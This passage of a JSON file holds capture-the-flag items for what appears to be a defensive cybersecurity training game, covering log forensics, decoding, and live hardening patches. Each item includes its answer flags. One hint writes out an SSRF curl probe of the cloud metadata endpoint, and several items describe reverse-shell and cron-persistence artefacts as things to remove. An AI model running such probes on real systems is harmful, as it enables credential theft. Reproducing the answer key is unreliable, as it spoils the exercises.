      "prompt": "[NETWORK LAB] Architect provisioned DMZ segment 10.20.30.16/28. Run \"cidr 10.20.30.16/28\" and submit the exact count of usable host IPs!",
      "answers": [
        "14",
        "14 hosts"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cidr 10.20.30.16/28 and check Usable Hosts.",
      "toolHint": "cidr",
      "lesson": "A /28 provides 16 total addresses minus network & broadcast = 14 usable hosts."
    },
    {
      "num": 28,
      "id": "CTF-028",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "Network Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "VLAN Network Base Isolation (/25)",
      "prompt": "[NETWORK LAB] Intrusion alert cites host 172.16.88.200 inside a /25 VLAN. Run \"cidr 172.16.88.200/25\" and submit the exact network base IP to isolate that VLAN!",
      "answers": [
        "172.16.88.128"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cidr 172.16.88.200/25 and read Network.",
      "toolHint": "cidr",
      "lesson": "Identifying the exact /25 half lets responders quarantine one VLAN cleanly."
    },
    {
      "num": 29,
      "id": "CTF-029",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Chained Hex -> Base64 Payload Unwrap",
      "prompt": "[CRYPTO LAB] Proxy log captured double-wrapped beacon: \"526c4e3751306842535535665130784651564a664d6a6c39\". Unwrap Hex first, then Base64 (or use \"autodecode\")!",
      "answers": [
        "fs{chain_clear_29}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: hex2txt <payload> -> b64dec <result>  (or autodecode <payload>)",
      "toolHint": "hex2txt",
      "lesson": "Multi-stage decoders are daily tools for SOC analysts triaging obfuscated HTTP beacons."
    },
    {
      "num": 30,
      "id": "CTF-030",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Chained URL -> Base64 OAuth Param",
      "prompt": "[CRYPTO LAB] Captured query parameter: \"%52%6C%4E%37%55%45%46%44%53%30%56%55%58%30%64%56%51%56%4A%45%58%7A%4D%77%66%51%3D%3D\". Chain \"urldec\" then \"b64dec\" to capture the flag!",
      "answers": [
        "fs{packet_guard_30}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: urldec <val> -> b64dec <val>",
      "toolHint": "urldec",
      "lesson": "Always unwrap transport encoding (URL) before payload encoding (Base64)."
    },
    {
      "num": 31,
      "id": "CTF-031",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Web & Cloud Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Live SSRF Cloud Metadata Probe (10.10.30.33)",
      "prompt": "[WEB LAB] Probe the vulnerable fetcher at \"curl -i http://10.10.30.33/fetch?url=http://169.254.169.254/latest/meta-data/\" (or inspect /var/log/nginx/access.log) and capture the exposed IMDSv1 AuditFlag!",
      "answers": [
        "fs{ssrf_imdsv1_block}",
        "fs{ssrf_imds_31}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: curl -i http://10.10.30.33/fetch?url=http://169.254.169.254/latest/meta-data/",
      "toolHint": "curl",
      "lesson": "Blocking 169.254.0.0/16 & enforcing IMDSv2 stops SSRF metadata credential theft."
    },
    {
      "num": 32,
      "id": "CTF-032",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Web Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Live CORS Reflected Origin Audit & Fix",
      "prompt": "[⚡ LIVE ACTION] Probe \"curl -i http://10.10.50.90/api/me\" — it reflects untrusted Origin with Allow-Credentials: true! Seal CORS LIVE with \"patch cors allowlist\"!",
      "answers": [
        "fs{cors_reflect_creds}",
        "fs{patch_cors_allowlist}"
      ],
      "actionPatterns": [
        "^patch\\s+cors\\s+allowlist$"
      ],
      "actionExample": "patch cors allowlist",
      "hint": "Step 1: curl -i http://10.10.50.90/api/me  |  Step 2: patch cors allowlist",
      "toolHint": "patch",
      "lesson": "Never reflect arbitrary Origin headers alongside Access-Control-Allow-Credentials: true."
    },
    {
      "num": 33,
      "id": "CTF-033",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Web & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Intercepted JWT Claim Extraction",
      "prompt": "[CRYPTO/WEB LAB] Inspect this intercepted JWT using \"jwtdec\": \"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbmFseXN0Iiwic2NvcGUiOiJhdWRpdCIsImZsYWciOiJGU3tKV1RfVkVSSUZJRURfMzN9In0.sig\". Submit the exact flag claim!",
      "answers": [
        "fs{jwt_verified_33}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: jwtdec <token>",
      "toolHint": "jwtdec",
      "lesson": "JWT payloads are only Base64URL encoded — never store secrets inside JWT claims."
    },
    {
      "num": 34,
      "id": "CTF-034",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Web Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Live JWT Algorithm Pinning Fix",
      "prompt": "[⚡ LIVE ACTION] Audit \"/opt/app/jwt_verify.js\" via \"cat /opt/app/jwt_verify.js\" — it trusts dynamic hdr.alg (allowing alg:none & HS256 downgrade!). Patch it LIVE with \"patch jwt pin=RS256\"!",
      "answers": [
        "fs{patch_jwt_rs256}"
      ],
      "actionPatterns": [
        "^patch\\s+jwt\\s+pin=(rs256|eddsa)$"
      ],
      "actionExample": "patch jwt pin=RS256",
      "hint": "Step 1: cat /opt/app/jwt_verify.js  |  Step 2: patch jwt pin=RS256",
      "toolHint": "patch",
      "lesson": "Always pin an explicit verification algorithm allowlist server-side instead of trusting token headers."
    },
    {
      "num": 35,
      "id": "CTF-035",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Web & Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Access Log IDOR Ownership Bypass Hunt",
      "prompt": "[WEB FORENSICS] Grep \"/var/log/nginx/access.log\" for \"invoices\" (\"grep invoices /var/log/nginx/access.log\") to catch tenant 1042 accessing invoice 1043 and capture the FS{...} incident tag!",
      "answers": [
        "fs{idor_inv_1043}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: grep invoices /var/log/nginx/access.log",
      "toolHint": "grep",
      "lesson": "Enforce server-side object ownership checks (WHERE id=? AND owner=session.uid) on every record."
    },
    {
      "num": 36,
      "id": "CTF-036",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Web & Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Blind SQLi Latency Anomaly Hunt",
      "prompt": "[WEB FORENSICS] Search \"/var/log/nginx/access.log\" for \"SLEEP\" (\"grep SLEEP /var/log/nginx/access.log\") to catch a 5-second blind SQLi latency spike and capture its FS{...} tag!",
      "answers": [
        "fs{blind_sqli_5018}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: grep SLEEP /var/log/nginx/access.log",
      "toolHint": "grep",
      "lesson": "Parameterized prepared statements separate SQL syntax from user inputs permanently."
    },
    {
      "num": 37,
      "id": "CTF-037",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Web Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Live SameSite Anti-CSRF Cookie Hardening",
      "prompt": "[⚡ LIVE ACTION] Review \"curl -i http://10.10.14.11/\" — fs_sess lacks SameSite protection against cross-site POST forgery. Enforce SameSite LIVE via \"patch cookie samesite=strict\"!",
      "answers": [
        "fs{patch_cookie_samesite}"
      ],
      "actionPatterns": [
        "^patch\\s+cookie\\s+samesite=(strict|lax)$"
      ],
      "actionExample": "patch cookie samesite=strict",
      "hint": "Execute live command: patch cookie samesite=strict",
      "toolHint": "patch",
      "lesson": "Combine SameSite=Strict/Lax cookies with per-session synchronizer tokens on state-changing routes."
    },
    {
      "num": 38,
      "id": "CTF-038",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Web & Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "WAF XML External Entity Probe Hunt",
      "prompt": "[WEB FORENSICS] Search \"/var/log/waf.log\" for \"ENTITY\" (\"grep ENTITY /var/log/waf.log\") to inspect the blocked XXE DTD probe and capture its FS{...} tag!",
      "answers": [
        "fs{xxe_dtd_blocked}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: grep ENTITY /var/log/waf.log",
      "toolHint": "grep",
      "lesson": "Disable DTD/DOCTYPE and external entity resolution in every XML parser."
    },
    {
      "num": 39,
      "id": "CTF-039",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "Network Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Live Xmas Scan PCAP Forensics",
      "prompt": "[FORENSICS LAB] Inspect \"pcap syn_xmas.pcap\" to locate the anomalous [FPU] (FIN+PSH+URG) stealth probe and capture its FS{...} flag!",
      "answers": [
        "fs{pcap_xmas_fpu}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: pcap syn_xmas.pcap and read the [FPU] packet line.",
      "toolHint": "pcap",
      "lesson": "Stateful firewalls drop malformed TCP flag combinations like FIN+PSH+URG at the perimeter."
    },
    {
      "num": 40,
      "id": "CTF-040",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "Network Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Live RDP SYN Burst PCAP Hunt",
      "prompt": "[FORENSICS LAB] Inside \"pcap syn_xmas.pcap\", inspect the half-open TCP SYN probe targeting port 3389 and capture its FS{...} flag!",
      "answers": [
        "fs{pcap_syn_3389}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: pcap syn_xmas.pcap and read the port 3389 probe line.",
      "toolHint": "pcap",
      "lesson": "Enabling tcp_syncookies=1 and placing RDP behind WireGuard neutralizes internet SYN scanning."
    },
    {
      "num": 41,
      "id": "CTF-041",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "Network Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Live Layer-2 ARP Poisoning PCAP Hunt",
      "prompt": "[FORENSICS LAB] Inspect \"pcap arp_mitm.pcap\" to identify the spoofed gateway MAC address claiming 192.168.1.1 and submit its FS{...} flag!",
      "answers": [
        "fs{arp_mitm_deadbeef}",
        "de:ad:be:ef:13:37"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: pcap arp_mitm.pcap and spot the duplicate spoofed MAC!",
      "toolHint": "pcap",
      "lesson": "Dynamic ARP Inspection (DAI) + end-to-end TLS/VPN encryption stop LAN Layer-2 MITM hijacking."
    },
    {
      "num": 42,
      "id": "CTF-042",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "OSINT",
      "domain": "OSINT & DNS",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Live DNS Zone Transfer Leak Inspection",
      "prompt": "[OSINT LAB] Inspect \"dig mirage.fs.local\" for the misconfigured AXFR zone-transfer shadow-ops TXT leak and capture the FS{...} flag!",
      "answers": [
        "fs{dns_axfr_zone_99}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: dig mirage.fs.local and check the shadow-ops record.",
      "toolHint": "dig",
      "lesson": "Restrict DNS AXFR zone transfers strictly to TSIG-authenticated secondary nameservers."
    },
    {
      "num": 43,
      "id": "CTF-043",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "Forensics & Incident Response",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Live Cron Reverse-Shell Process Eradication",
      "prompt": "[⚡ LIVE ACTION] Run \"ps aux\" & \"ss -tulnp\" to locate the second rogue process: a bash reverse shell connected to 198.51.100.77:4444! Terminate its exact PID LIVE via \"kill -9 <pid>\"!",
      "answers": [
        "fs{revshell_pid_5190}"
      ],
      "actionPatterns": [
        "^kill\\s+(-9\\s+)?5190$"
      ],
      "actionExample": "kill -9 5190",
      "hint": "Step 1: ps aux (find PID 5190)  |  Step 2: kill -9 5190",
      "toolHint": "kill",
      "lesson": "Inspecting both process trees and ESTAB sockets catches active reverse shells before lateral spread."
    },
    {
      "num": 44,
      "id": "CTF-044",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Cloud & Web Lab",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Live S3 Public Bucket ACL Audit & Seal",
      "prompt": "[⚡ LIVE ACTION] Probe \"curl http://10.10.30.33/s3-bucket-acl\" — the archive bucket allows AllUsers READ! Seal public bucket access LIVE via \"patch s3 block-public\"!",
      "answers": [
        "fs{s3_acl_public_33}",
        "fs{patch_s3_block}"
      ],
      "actionPatterns": [
        "^patch\\s+s3\\s+block-public$"
      ],
      "actionExample": "patch s3 block-public",
      "hint": "Step 1: curl http://10.10.30.33/s3-bucket-acl  |  Step 2: patch s3 block-public",
      "toolHint": "patch",
      "lesson": "Account-level Block Public Access + least-privilege IAM policies prevent cloud bucket leaks."
    },
    {
      "num": 45,
      "id": "CTF-045",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "Forensics & SSH",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Live Rogue SSH Authorized Key Hunt",
      "prompt": "[FORENSICS LAB] Inspect \"/home/analyst/.ssh/authorized_keys\" using \"cat ~/.ssh/authorized_keys\" — an attacker planted a backdoor key! Submit the FS{...} flag tagged on that rogue key.",
      "answers": [
        "fs{rogue_ssh_key_77}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat ~/.ssh/authorized_keys",
      "toolHint": "cat",
      "lesson": "Always audit ~/.ssh/authorized_keys during incident response because attackers plant stealth SSH keys for persistence."
    },
    {
      "num": 46,
      "id": "CTF-046",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "Linux Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Live AppArmor Profile Enforcement",
      "prompt": "[⚡ LIVE ACTION] Harden workstation-01 service confinement profiles LIVE by executing \"patch apparmor enforce\" to lock Nginx and worker binaries inside Mandatory Access Control!",
      "answers": [
        "fs{patch_apparmor_enforce}"
      ],
      "actionPatterns": [
        "^patch\\s+apparmor\\s+enforce$"
      ],
      "actionExample": "patch apparmor enforce",
      "hint": "Execute live command: patch apparmor enforce",
      "toolHint": "patch",
      "lesson": "Enforcing AppArmor profiles confines web servers and parsers even if an application bug is triggered."
    },
    {
      "num": 47,
      "id": "CTF-047",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "Forensics & Sockets",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Live Rogue Node Debug Port Termination",
      "prompt": "[⚡ LIVE ACTION] Run \"ss -tulnp\" — an exposed Node.js debug inspector is listening publicly on 0.0.0.0:9229! Find its PID via \"ps aux\" / \"ss -tulnp\" and terminate it LIVE via \"kill -9 <pid>\"!",
      "answers": [
        "fs{killed_node_6044}"
      ],
      "actionPatterns": [
        "^kill\\s+(-9\\s+)?6044$"
      ],
      "actionExample": "kill -9 6044",
      "hint": "Step 1: ss -tulnp (spot 0.0.0.0:9229 PID 6044)  |  Step 2: kill -9 6044",
      "toolHint": "kill",
      "lesson": "Exposing V8 inspector port 9229 on 0.0.0.0 grants unauthenticated arbitrary code execution — bind debuggers strictly to loopback."
    },
    {
      "num": 48,
      "id": "CTF-048",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Single-Byte XOR Keystream (0x2A)",
      "prompt": "[CRYPTO LAB] Memory dump yielded XOR-obfuscated string (key 0x2A): \"6c 79 51 69 73 68 6f 78 6e 6f 69 61 75 1e 12 57\". Decrypt with built-in \"xor 0x2A <hex>\".",
      "answers": [
        "fs{cyberdeck_48}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: xor 0x2A <hex bytes>",
      "toolHint": "xor",
      "lesson": "Single-byte XOR is heavily used in malware config blocks and decrypts instantly offline."
    },
    {
      "num": 49,
      "id": "CTF-049",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Reversed Caesar +7 Recovery",
      "prompt": "[CRYPTO LAB] Triage log contains reversed Caesar +7 payload: \"}94_KYHBNAVVY{ZM\". Reverse first (\"rev\"), then shift -7 (\"caesar -7\")!",
      "answers": [
        "fs{rootguard_49}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: rev <text> -> caesar -7 <result>",
      "toolHint": "rev",
      "lesson": "Unwrap chained transformations one deterministic step at a time in reverse order."
    },
    {
      "num": 50,
      "id": "CTF-050",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Crypto",
      "domain": "DFIR & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "SHA-256 Chain-of-Custody Verification",
      "prompt": "[CRYPTO LAB] Run built-in \"hash cyberdeck\" and submit the first 8 lowercase hexadecimal characters of the resulting SHA-256 digest!",
      "answers": [
        "e797a996",
        "e797a9960ae66084cc122a2cf48950f966ffbbdd3f03dc2b1b74e986c3c9a185"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: hash cyberdeck and copy the first 8 hex characters.",
      "toolHint": "hash",
      "lesson": "SHA-256 hashes prove digital evidence was not altered during DFIR chain-of-custody."
    },
    {
      "num": 51,
      "id": "CTF-051",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Web Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Live Subresource Integrity (SRI) Patch",
      "prompt": "[⚡ LIVE ACTION] Protect external CDN scripts from supply-chain tampering LIVE by executing \"patch sri enable\"!",
      "answers": [
        "fs{patch_sri_enable}"
      ],
      "actionPatterns": [
        "^patch\\s+sri\\s+enable$"
      ],
      "actionExample": "patch sri enable",
      "hint": "Execute live command: patch sri enable",
      "toolHint": "patch",
      "lesson": "Subresource Integrity (integrity=\"sha384-...\") ensures a compromised CDN cannot swap trusted JS/CSS files."
    },
    {
      "num": 52,
      "id": "CTF-052",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "Network Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Live DNS-over-HTTPS Egress Enforcement",
      "prompt": "[⚡ LIVE ACTION] Block unencrypted outbound UDP/53 leaks and enforce encrypted DNS-over-HTTPS/TLS LIVE via \"patch dns doh-block53\"!",
      "answers": [
        "fs{patch_dns_doh}"
      ],
      "actionPatterns": [
        "^patch\\s+dns\\s+doh-block53$"
      ],
      "actionExample": "patch dns doh-block53",
      "hint": "Execute live command: patch dns doh-block53",
      "toolHint": "patch",
      "lesson": "Blocking legacy UDP/53 egress forces endpoints to use encrypted DoH (443) or DoT (853)."
    },
    {
      "num": 53,
      "id": "CTF-053",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "DFIR & Logs",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Kernel auditd Syscall Execve Hunt",
      "prompt": "[FORENSICS LAB] Inspect \"/var/log/audit/audit.log\" using \"cat /var/log/audit/audit.log\" — find the syscall=59 alert where www-data spawned bash and capture its FS{...} tag!",
      "answers": [
        "fs{audit_syscall_59}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat /var/log/audit/audit.log and read line 1.",
      "toolHint": "cat",
      "lesson": "Kernel auditd rules on execve catch web workers spawning unexpected interactive shells immediately."
    },
    {
      "num": 54,
      "id": "CTF-054",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "Network Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Live TLS 1.3 Strict Enforcement",
      "prompt": "[⚡ LIVE ACTION] Earlier in \"pcap tls_c2.pcap\" we spotted a weak TLS 1.2 RC4 downgrade! Enforce TLS 1.3 strictly LIVE via \"patch tls version=1.3\"!",
      "answers": [
        "fs{patch_tls_13}"
      ],
      "actionPatterns": [
        "^patch\\s+tls\\s+version=1\\.3$"
      ],
      "actionExample": "patch tls version=1.3",
      "hint": "Execute live command: patch tls version=1.3",
      "toolHint": "patch",
      "lesson": "Enforcing TLS 1.3 with forward secrecy eliminates weak CBC/RC4/SHA-1 downgrade suites permanently."
    },
    {
      "num": 55,
      "id": "CTF-055",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "DFIR & DNS",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "DNS Zone Covert Hex Label Hunt",
      "prompt": "[FORENSICS LAB] Inspect \"/lab/evidence/dns_zone.txt\" (\"cat dns_zone.txt\"), extract the hex subdomain label before \".01.c2-sync.fs.local\", and decode it via \"hex2txt\"!",
      "answers": [
        "fs{dns_covert_55}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: cat dns_zone.txt -> hex2txt <leftmost hex label>",
      "toolHint": "cat",
      "lesson": "Monitoring abnormal DNS subdomain entropy and hex labels exposes covert DNS exfiltration rapidly."
    },
    {
      "num": 56,
      "id": "CTF-056",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "Linux & Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "Live Rogue SUID Binary Audit",
      "prompt": "[FORENSICS LAB] Inspect \"/var/log/audit/audit.log\" or \"/lab/evidence/crontab.bak\" — identify the unexpected root SUID binary path (mode 4755) planted on the host!",
      "answers": [
        "/usr/local/bin/sys_diag",
        "sys_diag"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: grep SUID /var/log/audit/audit.log  OR  cat crontab.bak",
      "toolHint": "grep",
      "lesson": "Auditing unexpected SUID binaries (\"find / -perm -4000\") catches local privilege escalation backdoors."
    },
    {
      "num": 57,
      "id": "CTF-057",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "Linux & Forensics",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Live Cron Persistence File Eradication",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/etc/cron.d/sys_health_sync\" via \"cat /etc/cron.d/sys_health_sync\" — a malicious persistence job respawns the reverse shell every 5 minutes! Delete it LIVE with \"rm /etc/cron.d/sys_health_sync\"!",
      "answers": [
        "fs{cron_persist_4444}"
      ],
      "actionPatterns": [
        "^rm\\s+(-[rf]+\\s+)?/etc/cron\\.d/sys_health_sync$"
      ],
      "actionExample": "rm /etc/cron.d/sys_health_sync",
      "hint": "Step 1: cat /etc/cron.d/sys_health_sync  |  Step 2: rm /etc/cron.d/sys_health_sync",
      "toolHint": "rm",
      "lesson": "Deleting dropped malware without removing cron/systemd persistence guarantees automatic re-infection."
    },
    {
      "num": 58,
      "id": "CTF-058",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "DFIR & Binary",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "Hidden ELF Beacon XOR Config Extraction",
      "prompt": "[FORENSICS LAB] Inspect \"/tmp/.xmr_beacon\" via \"strings /tmp/.xmr_beacon\", note its ELF magic (7F 45 4C 46) and XOR key 0x55, then decrypt its payload_hex using \"xor 0x55 <hex>\"!",
      "answers": [
        "fs{elf_beacon_0x55}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: strings /tmp/.xmr_beacon -> xor 0x55 <payload_hex>",
      "toolHint": "strings",
      "lesson": "Extracting .rodata strings and decrypting XOR config blocks reveals malware C2 infrastructure offline."
    },
    {
      "num": 59,
      "id": "CTF-059",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "DFIR & Carving",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "Disguised Polyglot Upload Header Inspection",
      "prompt": "[FORENSICS LAB] Inspect \"/var/www/uploads/invoice.jpg\" via \"cat /var/www/uploads/invoice.jpg\" — its magic bytes are 4D 5A (Windows PE/MZ), not JPEG! Submit the EMBEDDED_TAG flag!",
      "answers": [
        "fs{magic_polyglot_mz}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat /var/www/uploads/invoice.jpg",
      "toolHint": "cat",
      "lesson": "Always validate uploaded files by binary magic bytes rather than trusting client extensions."
    },
    {
      "num": 60,
      "id": "CTF-060",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "DFIR & Carving",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "Archive Traversal Header Inspection (report.docx)",
      "prompt": "[FORENSICS LAB] Inspect \"/var/www/uploads/report.docx\" via \"cat /var/www/uploads/report.docx\" — catch the Zip Slip member inside the 50 4B 03 04 archive and submit its EMBEDDED_TAG!",
      "answers": [
        "fs{pkzip_slip_504b}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat /var/www/uploads/report.docx",
      "toolHint": "cat",
      "lesson": "Verify canonical realpath boundaries before extracting any ZIP/DOCX/JAR archive member."
    },
    {
      "num": 61,
      "id": "CTF-061",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "Malware & MITRE",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "SOC Rulebook: Ransomware Encryption Mapping",
      "prompt": "[FORENSICS LAB] Inspect \"/lab/evidence/yara_sigma_soc.txt\" via \"grep T1486 yara_sigma_soc.txt\" to retrieve the exact MITRE ATT&CK Ransomware Encryption mapping flag!",
      "answers": [
        "fs{mitre_t1486_enc}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: grep T1486 yara_sigma_soc.txt",
      "toolHint": "grep",
      "lesson": "Mapping incidents to MITRE ATT&CK IDs (T1486) aligns detection rules across SIEM and EDR teams."
    },
    {
      "num": 62,
      "id": "CTF-062",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "Malware & MITRE",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "SOC Rulebook: Phishing Initial Access Mapping",
      "prompt": "[FORENSICS LAB] Query \"/lab/evidence/yara_sigma_soc.txt\" via \"grep T1566 yara_sigma_soc.txt\" and extract the T1566 Phishing mapping flag!",
      "answers": [
        "fs{mitre_t1566_phish}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: grep T1566 yara_sigma_soc.txt",
      "toolHint": "grep",
      "lesson": "Combining DMARC p=reject + FIDO2 passkeys neutralizes T1566 phishing credential capture."
    },
    {
      "num": 63,
      "id": "CTF-063",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "Malware & MITRE",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "SOC Rulebook: Credential Dumping Mapping",
      "prompt": "[FORENSICS LAB] Query \"/lab/evidence/yara_sigma_soc.txt\" via \"grep T1003 yara_sigma_soc.txt\" and extract the T1003 OS Credential Dumping flag!",
      "answers": [
        "fs{mitre_t1003_creds}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: grep T1003 yara_sigma_soc.txt",
      "toolHint": "grep",
      "lesson": "Strict ptrace_scope=2 + Credential Guard blocks memory/shadow credential harvesting."
    },
    {
      "num": 64,
      "id": "CTF-064",
      "tier": "hard",
